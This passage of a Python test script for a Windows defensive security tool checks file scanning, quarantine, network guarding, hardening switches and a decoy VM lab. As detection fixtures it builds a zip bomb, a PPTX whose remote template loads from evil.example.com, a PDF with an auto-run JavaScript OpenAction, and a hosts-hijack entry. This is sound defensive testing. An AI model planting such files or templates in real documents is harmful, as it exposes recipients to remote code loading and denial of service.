_f1 = _ni.enrich_flow({"rip": "8.8.8.8", "ip_scope": "public", "level": "clean", "signer_cn": "Google LLC"}, {"8.8.8.8": ["dns.google"]})
check("official match detected", _f1["official_status"] == "official" and _f1["domain"] == "dns.google" and _f1["geo_ok"] and not _f1["geo_highlight"], (_f1["official_status"], _f1["domain"]))
_f2 = _ni.enrich_flow({"rip": "8.8.8.8", "ip_scope": "public", "level": "high", "signer_cn": "Google LLC"}, {"8.8.8.8": ["www.microsoft.com"]})
check("publisher-domain mismatch flagged + geo highlight", _f2["official_status"] == "mismatch" and _f2["geo_highlight"] is True and "非发布者" in _f2["official_zh"], _f2["official_zh"][:40])
_f3 = _ni.enrich_flow({"rip": "223.5.5.5", "ip_scope": "public", "level": "clean", "signer_cn": "Google LLC"}, {"223.5.5.5": ["cdn.example.com"]})
check("unknown domain -> unofficial with geo", _f3["official_status"] == "unofficial" and "中国" in _f3["geo_region"], (_f3["official_status"], _f3["geo_region"]))
_f4 = _ni.enrich_flow({"rip": "1.1.1.1", "ip_scope": "public", "level": "clean", "signer_cn": ""}, {})
check("no dns record -> domain unknown + geo present", _f4["official_status"] == "unknown" and _f4["domain"] == "" and bool(_f4["geo_region"]), (_f4["official_status"], _f4["geo_region"]))
_f5 = _ni.enrich_flow({"rip": "192.168.1.1", "ip_scope": "private", "level": "high", "signer_cn": ""}, {})
check("private ip not geolocated / no highlight", _f5["geo_ok"] is False and "内网" in _f5["geo_region"] and _f5["geo_highlight"] is False, _f5["geo_region"])
_f6 = _ni.enrich_flow({"rip": "8.8.8.8", "ip_scope": "public", "level": "clean", "signer_cn": "Google LLC"}, {"8.8.8.8": ["www.microsoft.com"]})
check("clean flow with publisher-domain mismatch is NOT red-highlighted", _f6["official_status"] == "mismatch" and _f6["geo_highlight"] is False)
_f7 = _ni.classify_official("", '"Anomaly Innovations', ["opencode.ai"])
check("opencode publisher matches opencode.ai official", _f7["official_status"] == "official", _f7["official_zh"][:50])
_f8 = _ni.classify_official("", "Python Software Foundation", ["api.github.com"])
check("unmapped publisher + vendor domain -> thirdparty wording mentions publisher", _f8["official_status"] == "thirdparty" and "不在内置厂商对照表" in _f8["official_zh"], _f8["official_zh"][:60])
_f9 = _ni.classify_official("", "Google LLC", ["cdn.akamai.net", "update.googleapis.com"])
check("multi-domain IP prefers publisher's own vendor domain", _f9["domain"] == "update.googleapis.com" and _f9["official_status"] == "official", _f9["domain"])
_nm_src = open(os.path.join(DEV, "app", "netmon.py"), encoding="utf-8", errors="replace").read()
check("netmon carries signer_cn & ip_scope", '"signer_cn": f.get("signer_cn", "")' in _nm_src and '"ip_scope": f.get("ip_scope", "")' in _nm_src)
_appjs2 = open(os.path.join(DEV, "app", "web", "app.js"), encoding="utf-8", errors="replace").read()
check("network UI shows domain/official/geo", all(k in _appjs2 for k in ("rdom", "rgeo", "官方地址核验", "IP 位置（离线库）")))

# ---------------- v2027.1.3.1 深度文件检测（压缩包炸弹 / PPT·Office 注入 / PDF 脚本）+ 打开前自动隔离 + 弹窗 ----------------
print("== deep file guard + auto quarantine + popup + public-network defense (v2027.1.3.1) ==")
_dd = os.path.join(ROOT, "deepfg"); os.makedirs(_dd)
_zb = os.path.join(_dd, "bomb.zip")
with zipfile.ZipFile(_zb, "w", compression=zipfile.ZIP_DEFLATED, compresslevel=9) as _z:
    _z.writestr("zeros.bin", b"\x00" * (40 * 1024 * 1024))
_r = fileguard._static_analyze(_zb, sig_result={"kind": "unknown"})
check("zip bomb detected (FG041) high/critical", any(x["rule_id"] == "FG041" for x in _r["reasons"]) and _r["level"] in ("high", "critical"),
      (_r["level"], [x["rule_id"] for x in _r["reasons"]]))
_pp = os.path.join(_dd, "invoice.pptx")
with zipfile.ZipFile(_pp, "w") as _z:
    _z.writestr("[Content_Types].xml", "<Types/>")
    _z.writestr("ppt/presentation.xml", "<p:presentation/>")
    _z.writestr("ppt/slides/_rels/slide1.xml.rels",
                '<?xml version="1.0"?><Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">'
                '<Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/attachedTemplate" '
                'Target="http://evil.example.com/t.dotm" TargetMode="External"/></Relationships>')
    _z.writestr("ppt/embeddings/oleObject1.bin", b"\xd0\xcf\x11\xe0" + b"x" * 64)
_r2 = fileguard._static_analyze(_pp, sig_result={"kind": "unknown"})
check("pptx embedded object + remote template -> FG042/FG043 high+",
      any(x["rule_id"] == "FG042" for x in _r2["reasons"]) and any(x["rule_id"] == "FG043" for x in _r2["reasons"])
      and _r2["level"] in ("high", "critical"), (_r2["level"], [x["rule_id"] for x in _r2["reasons"]]))
_pp2 = os.path.join(_dd, "clean.pptx")
with zipfile.ZipFile(_pp2, "w") as _z:
    _z.writestr("[Content_Types].xml", "<Types/>")
    _z.writestr("ppt/presentation.xml", "<p:presentation/>")
_r2b = fileguard._static_analyze(_pp2, sig_result={"kind": "unknown"})
check("clean pptx stays clean", _r2b["level"] == "clean" and not any(x["rule_id"] in ("FG042", "FG043") for x in _r2b["reasons"]),
      (_r2b["level"], [x["rule_id"] for x in _r2b["reasons"]]))
_ep = os.path.join(_dd, "evil.pdf")
open(_ep, "wb").write(b"%PDF-1.7\n1 0 obj << /Type /Catalog /OpenAction 2 0 R >> endobj\n2 0 obj << /S /JavaScript /JS app.alert(1) >> endobj\n%%EOF")
_r3 = fileguard._static_analyze(_ep, sig_result={"kind": "unknown"})
check("pdf with JavaScript/OpenAction -> FG045 high", any(x["rule_id"] == "FG045" for x in _r3["reasons"]) and _r3["level"] in ("high", "critical"),
      (_r3["level"], [x["rule_id"] for x in _r3["reasons"]]))
_op = os.path.join(_dd, "ok.pdf")
open(_op, "wb").write(b"%PDF-1.4\n1 0 obj << /Type /Catalog >> endobj\n%%EOF")
_r3b = fileguard._static_analyze(_op, sig_result={"kind": "unknown"})
check("clean pdf stays clean", _r3b["level"] == "clean" and not any(x["rule_id"] == "FG045" for x in _r3b["reasons"]), _r3b["level"])

# 打开前自动隔离（在隔离测试根下验证移动→回调→还原）
_qroot2 = os.path.join(ROOT, "q2"); _qidx2 = os.path.join(_qroot2, "index.json")
_old_root2, _old_idx2, _old_lock2 = quarantine.ROOT, quarantine.INDEX, quarantine._lockdown
quarantine.ROOT, quarantine.INDEX = _qroot2, _qidx2
quarantine._lockdown = lambda path: None
try:
    _watch = os.path.join(ROOT, "watch2"); os.makedirs(_watch)
    _got = []
    _fg = fileguard.FileGuard(on_finding=lambda res: _got.append(res), run_defender=False, scan_roots=[_watch])
    _fg.scan_now(baseline=True)
    _b2 = os.path.join(_watch, "资料.zip")
    with zipfile.ZipFile(_b2, "w", compression=zipfile.ZIP_DEFLATED, compresslevel=9) as _z:
        _z.writestr("a.bin", b"\x00" * (40 * 1024 * 1024))
    _fg.scan_now(False); time.sleep(0.7); _q2 = _fg.scan_now(False)
    for _p in _q2:
        _fg._process_path(_p)
    check("auto quarantine moves high-risk file before open", (not os.path.exists(_b2)) and len(_got) == 1
          and bool((_got[0].get("auto_quarantine") or {}).get("ok")) and _fg.auto_quarantined == 1,
          (os.path.exists(_b2), len(_got), _fg.status().get("auto_quarantined")))
    check("auto quarantine adds FG050 reason + keeps original path", bool(_got) and any(
        x["rule_id"] == "FG050" for x in _got[0]["reasons"]) and os.path.normcase(_got[0]["path"]) == os.path.normcase(_b2),
          [x["rule_id"] for x in _got[0]["reasons"]] if _got else "")
    _qi = quarantine.list_items()
    check("auto quarantine entry recorded with hash", len(_qi) == 1 and _qi[0]["source"] == "fileguard-auto" and len(_qi[0]["sha256"]) == 64)
    _rr = quarantine.restore(_qi[0]["id"]) if _qi else {}
    check("auto quarantine can be restored (user choice)", bool(_rr.get("ok")) and os.path.isfile(_b2), _rr.get("msg"))
finally:
    quarantine.ROOT, quarantine.INDEX = _old_root2, _old_idx2
    quarantine._lockdown = _old_lock2

check("quarantine allows office/pdf types", all(x in quarantine.ALLOWED_EXTS for x in (".pptx", ".pdf", ".docx", ".xlsx", ".docm")))
_qsrc = open(os.path.join(DEV, "app", "quarantine.py"), encoding="utf-8", errors="replace").read()
check("quarantine allowed exts source updated", '".pptx"' in _qsrc and '".pdf"' in _qsrc)

# 公共网络安全防护（纯函数判定，不碰真实网络）
import netguard as _ng
_clean = {"gateway_ip": "192.168.1.1", "gateway_mac": "aa-bb-cc-dd-ee-01", "gateway_macs": ["aa-bb-cc-dd-ee-01"],
          "dns": ["192.168.1.1"], "ipv4": ["192.168.1.23"], "ssid": "CafeWiFi",
          "wifi": {"ssid": "CafeWiFi", "auth": "WPA2-个人"}, "proxy": {"enable": False, "server": "", "pac": ""},
          "firewall": [{"name": "Domain", "enabled": True}, {"name": "Public", "enabled": True}]}
_e1 = _ng.evaluate(dict(_clean), None, "", {})
check("netguard clean network -> ok", _e1["risk"] == "ok" and not _e1["findings"], _e1["risk"])
_e2 = _ng.evaluate(dict(_clean), {"gateway_mac": "aa-bb-cc-dd-ee-99", "dns": ["192.168.1.1"]}, "", {})
check("netguard gateway MAC change -> NG001 high", _e2["risk"] == "high" and any(f["rule_id"] == "NG001" for f in _e2["findings"]),
      [(f["rule_id"], f["level"]) for f in _e2["findings"]])
_e3 = _ng.evaluate(dict(_clean, gateway_macs=["aa-bb-cc-dd-ee-01", "aa-bb-cc-dd-ee-02"]), None, "", {})
check("netguard multiple MACs for gateway -> NG001 high", _e3["risk"] == "high" and any(f["rule_id"] == "NG001" for f in _e3["findings"]))
_e4 = _ng.evaluate(dict(_clean), None, "1.2.3.4 www.microsoft.com\n", {})
check("netguard hosts hijack -> NG002 high", _e4["risk"] == "high" and any(f["rule_id"] == "NG002" and f["level"] == "high" for f in _e4["findings"]))
_e5 = _ng.evaluate(dict(_clean), None, "", {"dns.google": ["1.2.3.4"]})
check("netguard DNS cache poisoning -> NG002 high", _e5["risk"] == "high" and any("投毒" in f["title"] for f in _e5["findings"]))
_e6 = _ng.evaluate(dict(_clean, wifi={"ssid": "FreeWiFi", "auth": "开放"}, proxy={"enable": True, "server": "10.0.0.5:8080", "pac": "http://x/p.pac"},
                        firewall=[{"name": "Public", "enabled": False}]), None, "", {})
check("netguard open wifi / proxy / firewall -> medium findings", _e6["risk"] == "medium" and
      all(any(f["rule_id"] == r for f in _e6["findings"]) for r in ("NG003", "NG004", "NG005")),
      [f["rule_id"] for f in _e6["findings"]])
_ngsrc = open(os.path.join(DEV, "app", "netguard.py"), encoding="utf-8", errors="replace").read()
check("netguard is local-defense only (disconnect/harden/trust)", all(k in _ngsrc for k in ("def disconnect_now", "def harden_firewall", "def trust_current", "Disable-NetAdapter", "BlockScanPorts")))
_svs = open(os.path.join(DEV, "app", "server.py"), encoding="utf-8", errors="replace").read()
check("server integrates popup + netguard APIs", all(k in _svs for k in ("/api/prompt/decision", "/api/netguard/scan", "/api/netguard/action", "_netguard_event", "_fileguard_on_result")))

# 弹窗调度器 + 原生弹窗辅助脚本
import alertpopup as _ap
_pm = _ap.PopupManager(os.path.join(DEV, "app"), os.path.join(ROOT, "data"), on_decision=lambda k, a, c: {"ok": True})
check("popup manager unavailable w/o python -> submit empty", _pm.submit("x", {}, "t", "h", ["l"], [{"id": "ok"}], port=1, token="t") == "")
check("popup manager unknown ticket rejected", _pm.decide("nope", "ok").get("ok") is False)
_pm2 = _ap.PopupManager(os.path.join(DEV, "app"), os.path.join(ROOT, "data"), on_decision=lambda k, a, c: {"ok": True},
                        helper_python=sys.executable)
_seen = []
_hold = threading.Event()
def _fake_popen(*a, **kw):
    _seen.append(a[0] if a else kw.get("args"))
    class _P:
        def wait(self_inner):
            _hold.wait(5.0)
            return 0
    return _P()
_ap_orig_popen = _ap.subprocess.Popen
_ap.subprocess.Popen = _fake_popen
try:
    _tk = _pm2.submit("fileguard_auto", {"entry_id": "e1"}, "t", "h", ["l"], [{"id": "restore"}, {"id": "keep", "default": True}],
                      port=1, token="tk")
    time.sleep(0.15)
    check("popup manager queues & launches helper", bool(_tk) and len(_seen) == 1 and _pm2.shown == 1, (_tk, _seen))
    check("popup manager payload has port/token/buttons", os.path.isfile(os.path.join(ROOT, "data", "popup_%s.json" % _tk)))
    _d = _pm2.decide(_tk, "restore")
    check("popup manager decision callback ok", bool(_d.get("ok")) and _pm2.last_decision.get("action") == "restore")
    check("popup manager cleans payload after decision", not os.path.isfile(os.path.join(ROOT, "data", "popup_%s.json" % _tk)))
    _hold.set()
finally:
    _ap.subprocess.Popen = _ap_orig_popen
_apsrc = open(os.path.join(DEV, "app", "alert_prompt.py"), encoding="utf-8", errors="replace").read()
check("alert prompt is topmost Win32 window w/ decision POST", "WS_EX_TOPMOST" in _apsrc and "/api/prompt/decision" in _apsrc and "SilverFoxAlertPromptWnd" in _apsrc)
_h = open(os.path.join(DEV, "app", "web", "index.html"), encoding="utf-8", errors="replace").read()
_gjs = open(os.path.join(DEV, "app", "web", "guardpages.js"), encoding="utf-8", errors="replace").read()
_fjs = open(os.path.join(DEV, "app", "web", "features.js"), encoding="utf-8", errors="replace").read()
check("UI shows public-network guard card", all(k in _h for k in ("ngCard", "公共网络安全检查", "断网隔离", "恢复网络")) and "ngRender" in _gjs)
check("UI shows auto-quarantine text for deep file guard", "压缩包炸弹" in _fjs and "已自动隔离" in _fjs and "PPT·Office 注入" in _fjs)

# ---------------- v2027.1.4.1 安全加固开关 + 一键举报 ----------------
print("== network hardening switches + one-click report (v2027.1.4.1) ==")
import harden as _hd
import report as _rp
# 注册表快照/写入/恢复（HKCU 测试子键，无副作用）
_test_key = r"Software\SilverFoxSentinelTest_%d" % os.getpid()
try:
    with winreg.CreateKey(winreg.HKEY_CURRENT_USER, _test_key) as _k:
        winreg.SetValueEx(_k, "Probe", 0, winreg.REG_DWORD, 7)
    _snap = _hd._reg_snap(winreg.HKEY_CURRENT_USER, _test_key, "Probe")
    check("harden reg snapshot reads dword", _snap["snap"].get("exists") and _snap["snap"].get("value") == 7, _snap)
    check("harden reg write modifies value", _hd._w_dword(winreg.HKEY_CURRENT_USER, _test_key, "Probe", 0)
          and _hd._r_val(winreg.HKEY_CURRENT_USER, _test_key, "Probe").get("value") == 0)
    check("harden reg restore returns original value", _hd._reg_apply_snap(_snap)
          and _hd._r_val(winreg.HKEY_CURRENT_USER, _test_key, "Probe").get("value") == 7)
    check("harden reg restore missing value deletes it", _hd._w_dword(winreg.HKEY_CURRENT_USER, _test_key, "NewVal", 1)
          and _hd._restore_val(winreg.HKEY_CURRENT_USER, _test_key, "NewVal", {"exists": False})
          and not _hd._r_val(winreg.HKEY_CURRENT_USER, _test_key, "NewVal").get("exists"))
finally:
    try:
        winreg.DeleteKey(winreg.HKEY_CURRENT_USER, _test_key)
    except Exception:
        pass
check("harden helper dns alis detection", _hd._dns_is_ali([{"servers": ["223.5.5.5", "223.6.6.6"]}]) is True
      and _hd._dns_is_ali([{"servers": ["192.168.1.1"]}]) is False and _hd._dns_is_ali([]) is False)
_raw = {"admin": True, "errors": [],
        "fw": [{"name": "Domain", "enabled": True, "allowInbound": 2}, {"name": "Private", "enabled": True, "allowInbound": 2},
               {"name": "Public", "enabled": True, "allowInbound": 0}],
        "mp": {"net": 1}, "smbC": {"reqSig": True, "insecureGuest": False, "sig": True},
        "smbS": {"reqSig": True, "smb1": False, "sig": False}, "blockRule": 1, "sharing": 0,
        "dns": [{"ifIndex": 1, "alias": "WLAN", "servers": ["223.5.5.5", "223.6.6.6"]}],
        "doh": [{"server": "223.5.5.5", "auto": True}, {"server": "223.6.6.6", "auto": True}],
        "vbs": {"status": 2, "running": [2], "configured": [2], "avail": [1, 2, 3]},
        "features": {"VirtualMachinePlatform": 0, "HypervisorPlatform": 0, "Microsoft-Hyper-V-All": -1}}
_st = _hd.build_status(_raw)
_byid = {x["id"]: x for x in _st["items"]}
check("harden status has >=14 switches", len(_st["items"]) >= 14, len(_st["items"]))
check("harden firewall/strict inbound/block ports states correct",
      _byid["firewall_all"]["on"] is True and _byid["strict_inbound_public"]["on"] is True and _byid["block_scan_ports"]["on"] is True)
check("harden sharing/smb/guest states correct",
      _byid["block_sharing_discovery"]["on"] is True and _byid["smb_signing"]["on"] is True and _byid["smb_guest_off"]["on"] is True)
check("harden defender network protection + DoH states",
      _byid["net_protection"]["on"] is True and _byid["doh_on"]["on"] is True)
check("harden hvci running state detected", _byid["hvci_on"]["on"] is True and "运行中" in _byid["hvci_on"]["state_zh"], _byid["hvci_on"]["state_zh"])
check("harden virtualization info includes VBS/HVCI/Credential Guard/features",
      any("VBS" in x for x in _st["virtualization"]["notes"]) and any("Credential Guard" in x for x in _st["virtualization"]["notes"])
      and _st["virtualization"]["features"].get("VirtualMachinePlatform") == 0)
check("harden SMBv1 read-only info present", len(_st.get("info_items") or []) == 1 and _st["info_items"][0]["id"] == "smb1_status")
_hdsrc = open(os.path.join(DEV, "app", "harden.py"), encoding="utf-8", errors="replace").read()
check("harden toggle has admin guard + saves originals + restore_all", "if not _is_admin():" in _hdsrc
      and "def _capture_orig" in _hdsrc and "def restore_all" in _hdsrc and "harden_saved.json" in _hdsrc)
# 一键举报材料
_r1 = _rp.bundle("alert", {"name": "发票.zip", "level": "critical", "exe": "下载目录", "time": "18:30:00",
                          "rules": [{"id": "FG041", "title": "压缩包炸弹特征", "evidence": "解压后约 900MB，压缩比 1200:1"}]}, "2027.1.4.1")
check("report bundle alert ok + saved locally", _r1.get("ok") and os.path.isfile(_r1.get("path") or "") and "FG041" in _r1.get("text", ""), _r1.get("path"))
_r2 = _rp.bundle("quarantine", {"id": "e1", "name": "evil.pptx", "original_path": "C:/Users/x/Downloads/evil.pptx",
                                "sha256": "a" * 64, "reason": "PPT/Office 内嵌可执行对象"}, "2027.1.4.1")
check("report bundle quarantine includes hash/reason", _r2.get("ok") and ("a" * 64) in _r2.get("text", "") and "内嵌可执行" in _r2.get("text", ""))
_r3 = _rp.bundle("flow", {"name": "python.exe", "pid": 123, "rip": "20.205.243.168", "rport": 443, "domain": "api.github.com",
                          "geo_region": "韩国 Seoul · Microsoft", "level": "high", "official_status": "thirdparty",
                          "official_zh": "已知厂商域名（GitHub）：api.github.com", "findings": [{"rule_id": "N001", "title": "规律外联", "evidence": "每 30 秒"}]}, "2027.1.4.1")
check("report bundle flow includes remote/domain/geo", _r3.get("ok") and "api.github.com" in _r3.get("text", "") and "20.205.243.168:443" in _r3.get("text", "") and "Seoul" in _r3.get("text", ""))
_ch = {c["id"]: c for c in _r1.get("channels", [])}
check("report channels include official 12321/cyberpolice/cverc/12377",
      all(k in _ch for k in ("12321", "cyberpolice", "cverc", "12377"))
      and _ch["12321"]["url"].startswith("https://www.12321.cn")
      and "cyberpolice.mps.gov.cn" in _ch["cyberpolice"]["url"]
      and "cverc.org.cn" in _ch["cverc"]["url"])
check("report text notes no auto upload", "未自动上传" in _r1.get("text", ""))
check("report path sanitizes kind", _rp.bundle("weird/../kind", {"name": "x"}, "t").get("ok") and "举报材料-" in _rp.bundle("alert", {"name": "x"}, "t").get("path", ""))
check("report writes json sidecar", all(os.path.isfile(x.get("json_path") or "") for x in (_r1, _r2, _r3)))
check("server integrates harden + report APIs", all(k in _svs for k in ("/api/harden/status", "/api/harden/toggle", "/api/harden/enable_all", "/api/harden/restore_all", "/api/report/bundle")))
_gjs2 = open(os.path.join(DEV, "app", "web", "guardpages.js"), encoding="utf-8", errors="replace").read()
_appjs3 = open(os.path.join(DEV, "app", "web", "app.js"), encoding="utf-8", errors="replace").read()
_h2 = open(os.path.join(DEV, "app", "web", "index.html"), encoding="utf-8", errors="replace").read()
check("UI has harden pane + switches + report modal",
      all(k in _h2 for k in ('id="pane-harden"', 'data-tab="harden"', 'id="reportMask"'))
      and "hdRender" in _gjs2 and "/api/harden/toggle" in _gjs2 and "openReport" in _appjs3 and "/api/report/bundle" in _appjs3)
_fjs2 = open(os.path.join(DEV, "app", "web", "features.js"), encoding="utf-8", errors="replace").read()
check("UI alerts and quarantine carry one-click report buttons",
      'data-rkind="alert"' in _appjs3 and 'data-rkind="cur"' in _appjs3 and 'data-rkind="quarantine"' in _fjs2)

# ---------------- v2027.1.5.1 多层虚拟机诱捕沙箱（VirtualBox + Alpine） ----------------
print("== multi-VM decoy lab (VirtualBox + Alpine, v2027.1.5.1) ==")
import vmlab as _vl
_e = _vl.parse_event_line("noise VMLAB_EVT {\"node\":\"sf-analysis-1\",\"type\":\"proc\",\"pid\":123,\"ppid\":1,\"comm\":\"sh\",\"exe\":\"/bin/busybox\",\"cmd\":\"sh /tmp/drop/payload.sh\"}", role="analysis")
check("vmlab parse proc event", _e and _e["type"] == "proc" and _e["pid"] == 123 and _e["role"] == "analysis", _e)
_f = _vl.parse_event_line("VMLAB_EVT {\"node\":\"sf-analysis-2\",\"type\":\"file\",\"name\":\"payload.sh\",\"size\":418}", role="analysis")
check("vmlab parse file event", _f and _f["type"] == "file" and _f["name"] == "payload.sh")
_h = _vl.parse_event_line("VMLAB_HIT GET /checkin?node=sf-analysis-1&pid=123 HTTP/1.1", role="decoy")
check("vmlab parse bait HTTP request", _h and _h["type"] == "bait_hit" and _h["method"] == "GET" and "/checkin" in _h["path"], _h)
check("vmlab ignores HTTP header lines", _vl.parse_event_line("VMLAB_HIT Host: 10.7.0.1:8081", role="decoy") is None
      and _vl.parse_event_line("VMLAB_HIT User-Agent: Wget", role="decoy") is None)
_cp = _vl.classify_event({"node": "sf-analysis-1", "type": "proc", "pid": 9, "comm": "sh", "cmd": "sh /tmp/drop/update_agent"})
_cn = _vl.classify_event({"node": "sf-analysis-1", "type": "net", "remote": "10.7.0.1", "port": 8081})
_cc = _vl.classify_event({"node": "sf-decoy", "type": "bait_hit", "method": "GET", "path": "/checkin?node=x"})
_cd = _vl.classify_event({"node": "sf-decoy", "type": "bait_hit", "method": "GET", "path": "/payload.sh"})
check("vmlab proc/net/checkin classified high", _cp["severity"] == "high" and _cn["severity"] == "high" and _cc["severity"] == "high"
      and "释放进程" in _cp["summary"] and "回连" in _cn["summary"])
check("vmlab payload download classified medium", _cd["severity"] == "medium" and "下载" in _cd["summary"])
_lab = _vl.VMLab(on_event=None)
check("vmlab env ready (VirtualBox + Alpine ISO present)", _lab.env_info(force=True).get("ready") is True
      and "7." in (_lab.env_info().get("version") or ""), _lab.env_info())
_n1 = _lab._vm_names(1)
_n3 = _lab._vm_names(3)
check("vmlab topology 1 decoy + N analysis", len(_n1) == 2 and len(_n3) == 4 and _n3[0]["role"] == "decoy"
      and [n["ip"] for n in _n3] == ["10.7.0.1", "10.7.0.2", "10.7.0.3", "10.7.0.4"]
      and len({n["mac"] for n in _n3}) == len(_n3), _n3)
import re as _re
_vl_hosts = _re.findall(r"https?://([^/\s\"']+)", _vl._PAYLOAD_SH + "\n" + _vl._DECOY_SETUP + "\n" + _vl._AGENT_SH)
check("vmlab scripts target only isolated 10.7.0.1", bool(_vl_hosts) and all(h.startswith("10.7.0.1") for h in _vl_hosts), _vl_hosts)
check("vmlab agent probes drop dir / proc / tcp via serial", all(k in _vl._AGENT_SH for k in ("/tmp/drop", "/proc/[0-9]*", "/proc/net/tcp", "VMLAB_EVT")))
check("vmlab status shape idle + notes", _lab.status().get("phase") == "idle" and isinstance(_lab.status().get("env"), dict)
      and any("intnet" in x for x in (_lab.status().get("notes") or [])))
_vlsrc = open(os.path.join(DEV, "app", "vmlab.py"), encoding="utf-8", errors="replace").read()
check("vmlab uses VirtualBox intnet + headless VMs", all(k in _vlsrc for k in ('"intnet"', 'INTNET = "sflab"', '"startvm"', '"controlvm", name, "poweroff"', "tcpserver")))
check("server integrates vmlab APIs + alert tag", all(k in _svs for k in ("/api/vmlab/status", "/api/vmlab/start", "/api/vmlab/stop", "_vmlab_event", "虚拟机诱捕")))
_gjs3 = open(os.path.join(DEV, "app", "web", "guardpages.js"), encoding="utf-8", errors="replace").read()
_h3 = open(os.path.join(DEV, "app", "web", "index.html"), encoding="utf-8", errors="replace").read()
check("UI has decoy lab pane with controls + events + logs", all(k in _h3 for k in ('id="pane-vmlab"', 'data-tab="vmlab"', 'id="vlStart"', 'id="vlStop"', 'id="vlEvents"', 'id="vlLogs"'))
      and "vlRender" in _gjs3 and "/api/vmlab/start" in _gjs3 and "analysis" in _gjs3)

# ---------------- v2027.1.2.10 常驻后台低占用：空闲降频 + WiFi 签名缓存 + 诱捕 VM 轻量/自动关闭 ----------------
print("== residency/perf tweaks (idle scan backoff, wifi cache, light VMs + auto-stop) ==")
check("server slows process scan when UI idle (>=30s no state -> max(interval,4s))",
      "_last_state_req" in _svs and "time.time() - getattr(self, \"_last_state_req\", 0.0) > 30.0" in _svs and "_iv = max(_iv, 4.0)" in _svs)
_ngsrc2 = open(os.path.join(DEV, "app", "netguard.py"), encoding="utf-8", errors="replace").read()
check("netguard caches netsh wifi signature (refresh on change or 30s)", "_WIFI_SIG_CACHE" in _ngsrc2 and "> 30.0" in _ngsrc2 and "_wifi_info()" in _ngsrc2)
check("vmlab VMs lighter: 384MB / 1 vCPU, auto-stop default", '"384"' in _vlsrc and '"--cpus", "1"' in _vlsrc and "auto_stop" in _vlsrc
      and "self.auto_stop = True" in _vlsrc and "self.auto_stopped" in _vlsrc)
_st_vl = _lab.status()
check("vmlab status exposes auto_stop/auto_stopped defaults", _st_vl.get("auto_stop") is True and _st_vl.get("auto_stopped") is False)
check("UI offers auto-close checkbox and auto-closed phase text", 'id="vlAutoStop"' in _h3 and "虚拟机已自动关闭" in _gjs3 and "auto_stop" in _gjs3)

# ---------------- v2027.1.2.11 原生窗口高 DPI 感知（修复 175% 缩放发糊） ----------------
print("== native host DPI awareness ==")
_nh_path = os.path.join(DEV, "native_host.ps1")
_nh_bytes = open(_nh_path, "rb").read()
_nhs = _nh_bytes.decode("utf-8-sig", "replace")
check("native host declares PerMonitorV2 before creating any form",
      _nh_bytes[:3] == b"\xef\xbb\xbf" and "SetHighDpiMode([System.Windows.Forms.HighDpiMode]::PerMonitorV2)" in _nhs
      and _nhs.index("SetHighDpiMode") < _nhs.index("New-Object System.Windows.Forms.Form"))
check("native host falls back to SetProcessDpiAwarenessContext and logs DPI info",
      "SetProcessDpiAwarenessContext" in _nhs and "GetDpiForSystem" in _nhs
      and "dpiAware=' + $script:dpiAware + ' scale=' + $script:dpiScale" in _nhs)
check("native host scales initial window size by dpiScale", "1520 * $sc" in _nhs and "960 * $sc" in _nhs)

# ---------------- v2027.1.2.12 COM / T004 误报修复 + 强制 HTTPS 不降级开关 ----------------
print("== COM/T004 false-positive fixes + force HTTPS hardening ==")
import rules as _rules
check("com path parser keeps spaces in unquoted LocalServer32",
      winapi._com_parse_exe(r"D:\Temp\wps-install\WPS Office\12.1.0.21541\office6\wps.exe /Automation")
      == r"D:\Temp\wps-install\WPS Office\12.1.0.21541\office6\wps.exe"
      and winapi._com_parse_exe(r"D:\Temp\wps-install\WPS Office\12.1.0.21541\office6\au.dll")
      == r"D:\Temp\wps-install\WPS Office\12.1.0.21541\office6\au.dll"
      and winapi._com_parse_exe(r'"C:\Program Files\Steam++\Steam++.exe" -ToastActivated')
      == r"C:\Program Files\Steam++\Steam++.exe")
_stale_com = {"guid": "{0D8B46EA-7D35-4921-B88C-7E2B1E2D80F0}", "field": "InprocServer32",
              "path": r"D:\Temp\wps-install\WPS Office\gone.dll",
              "exe": r"D:\Temp\wps-install\WPS Office\gone.dll", "hklm_exists": False, "hklm_path": ""}
check("rules_com skips stale HKCU CLSID pointing to missing file (WPS leftover)",
      _rules.rules_com({"com_hijack": [_stale_com]}, {}) == [])
_cdir = os.path.join(ROOT, "comtest"); os.makedirs(_cdir, exist_ok=True)
_cfp = os.path.join(_cdir, "comp.dll"); open(_cfp, "wb").write(b"MZ" + b"\0" * 62)
_e_com = {"guid": "{11111111-2222-3333-4444-555555555555}", "field": "InprocServer32",
          "path": _cfp, "exe": _cfp, "hklm_exists": False, "hklm_path": ""}
_r_uns = _rules.rules_com({"com_hijack": [_e_com]}, {_cfp.lower(): {"kind": "unsigned"}})
check("rules_com still flags unsigned existing dll in writable dir as critical",
      len(_r_uns) == 1 and _r_uns[0]["level"] == "critical" and _r_uns[0]["score"] >= 90, _r_uns[:1])
check("rules_com skips validly-signed HKCU CLSID (legit per-user registration)",
      _rules.rules_com({"com_hijack": [_e_com]}, {_cfp.lower(): {"kind": "ok"}}) == [])
_r_over = _rules.rules_com({"com_hijack": [dict(_e_com, hklm_exists=True, hklm_path=r"C:\Windows\System32\other.dll")]},
                          {_cfp.lower(): {"kind": "ok"}})
check("rules_com signed override of different HKLM target stays medium",
      len(_r_over) == 1 and _r_over[0]["level"] == "medium", _r_over[:1])
_tdir = os.path.join(ROOT, "tasktest"); os.makedirs(_tdir, exist_ok=True)
_tfp = os.path.join(_tdir, "updater.exe"); open(_tfp, "wb").write(b"MZ" + b"\0" * 62)
def _mk_t(p):
    return {"tasks": [{"name": "VendorUpdater", "path": "\\", "state": "Ready", "hidden": False,
                       "runlevel": "Limited", "userid": "u", "actions": [{"exec": p}], "triggers": []}]}
_tids = lambda a, sc: [f["rule_id"] for it in _rules.rules_tasks(a, sc) for f in it["findings"]]
check("T004 skips stale scheduled task whose target file is missing",
      _tids(_mk_t(os.path.join(_tdir, "gone.exe")), {}) == [])
check("T004 skips validly signed scheduled task target",
      "T004" not in _tids(_mk_t(_tfp), {_tfp.lower(): {"kind": "ok"}}))
check("T004 still flags unsigned existing target in writable dir",
      "T004" in _tids(_mk_t(_tfp), {_tfp.lower(): {"kind": "unsigned"}}))
check("persist com suspicious ignores stale missing exe",
      persist._com_suspicious({"exe": r"D:\Temp\wps-install\gone.dll", "raw": r"D:\Temp\wps-install\gone.dll"}) is False)
check("harden https_only switch exists with Edge+Chrome strict policies",
      _byid.get("https_only") is not None and "强制 HTTPS" in _byid["https_only"]["name"]
